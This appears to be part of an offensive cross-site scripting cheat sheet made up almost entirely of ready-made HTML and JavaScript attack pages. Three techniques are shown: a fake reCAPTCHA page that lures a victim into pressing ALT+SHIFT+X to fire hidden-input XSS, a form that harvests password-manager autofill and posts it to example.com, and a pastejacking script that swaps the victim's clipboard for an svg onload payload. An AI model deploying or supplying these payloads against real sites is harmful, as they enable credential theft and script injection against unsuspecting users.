## Exploit hidden input XSS

```html
<!DOCTYPE html>
<html>
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width">
  <link href="https://fonts.googleapis.com/css?family=Roboto" rel="stylesheet">
  <title>JS Bin</title>
  <style type="text/css">
    body {
      font-family: 'Roboto', sans-serif;
    }

    .logo {
      height: 30px;
      margin: 5px 10px;
      float: left;
    }

    h3 {
      border-bottom: 1px solid #d4dff6;
      color: #292636;
      font-size: 32px;
      font-weight: 300;
      letter-spacing: -.02em;
      line-height: 1.3em;
      margin: 20px 0 0 0;
      padding: 0 15px 18px 15px;
    }

    .wrapper iframe {
      margin: 30px;
    }

    #edit-with-js-bin {
      display: none !important;
    }
  </style>
</head>
<body>
  <img class="logo" src="https://www.google.com/recaptcha/intro/comingsoon/reCAPTCHA_logo.png" alt="">
  <h3>Please verify you are not a robot by pressing ALT + SHIFT + X</h3>
  <div class="wrapper">
    <iframe src="https://www.google.com/recaptcha/api2/anchor?k=6Le-wvkSAAAAAPBMRTvw0Q4Muexq9bi0DJwx_mJ-&co=aHR0cHM6Ly93d3cuZ29vZ2xlLmNvbTo0NDM.&hl=en&v=r20170823151541&size=normal&cb=q10i4ohlnep" frameborder="0" scrolling="no" width="304" height="78"></iframe>
  </div>
  <iframe src="" frameborder="0" height="1px" width="1px" onload="this.contentWindow.focus()" src="http://example.com/"></iframe>
</body>
</html>
```

## Steal credentials from password managers

Since the form is located on the same page thanks to XSS, some password managers will happily fill out the form

```html
<form action="https://example.com" method="POST">
	<input type="text" name="username" value="">
	<input type="password" name="password" value="">
	<input type="submit" value="Submit">
</form>
```

## Pastejacking

```html
<!DOCTYPE html>
<html>
<head>
  <title>Pastejacking the XSS payload</title>
  <style type="text/css">
    html {
      line-height: 1.15;
      -ms-text-size-adjust: 100%;
      -webkit-text-size-adjust: 100%;
    }
    body {
      margin: 0;
      text-align: center;
      font-family: sans-serif;
      background: #eee;
    }
    .card {
      padding: 30px;
      margin: 65px;
      background: #fff;
      border: 1px solid grey;
    }
    h1 {
      font-size: 2em;
      margin-bottom: 0.67em;
    }
    br {
      margin-bottom: 0.67em;
    }
  </style>
</head>
<body>

  <div class="card">
    <h1>Verify your email address</h1>

    <p>In order to start using your ACME account, you need to confirm your email address.</p>

    <b>http://example.com/verify/123456789</b>
    <br>
    <small>If you did not sign up for this account you can ignore this email and the account will be deleted.</small>
  </div>

  <script>
    // Pastejacking demo by https://github.com/dxa4481/Pastejacking
    function copyTextToClipboard(text) {
      var textArea = document.createElement("textarea");
      textArea.style.position = 'fixed';
      textArea.style.top = 0;
      textArea.style.left = 0;
      textArea.style.width = '2em';
      textArea.style.height = '2em';
      textArea.style.padding = 0;
      textArea.style.border = 'none';
      textArea.style.outline = 'none';
      textArea.style.boxShadow = 'none';
      textArea.style.background = 'transparent';
      textArea.value = text;
      document.body.appendChild(textArea);
      textArea.select();

      try {
        var successful = document.execCommand('copy');
        var msg = successful ? 'successful' : 'unsuccessful';
        console.log('Copying text command was ' + msg);
      } catch (err) {
        console.log('Oops, unable to copy');
      }

      document.body.removeChild(textArea);
    }

    document.addEventListener('keydown', function(event) {
        var ms = 800;  
        var start = new Date().getTime();
        var end = start;
        while(end < start + ms) {
            end = new Date().getTime();
        } 
        copyTextToClipboard('http//example.com/verify/123456789?q="><svg/onload=alert(1)>"\n');
    });
  </script>
</body>
</html>
```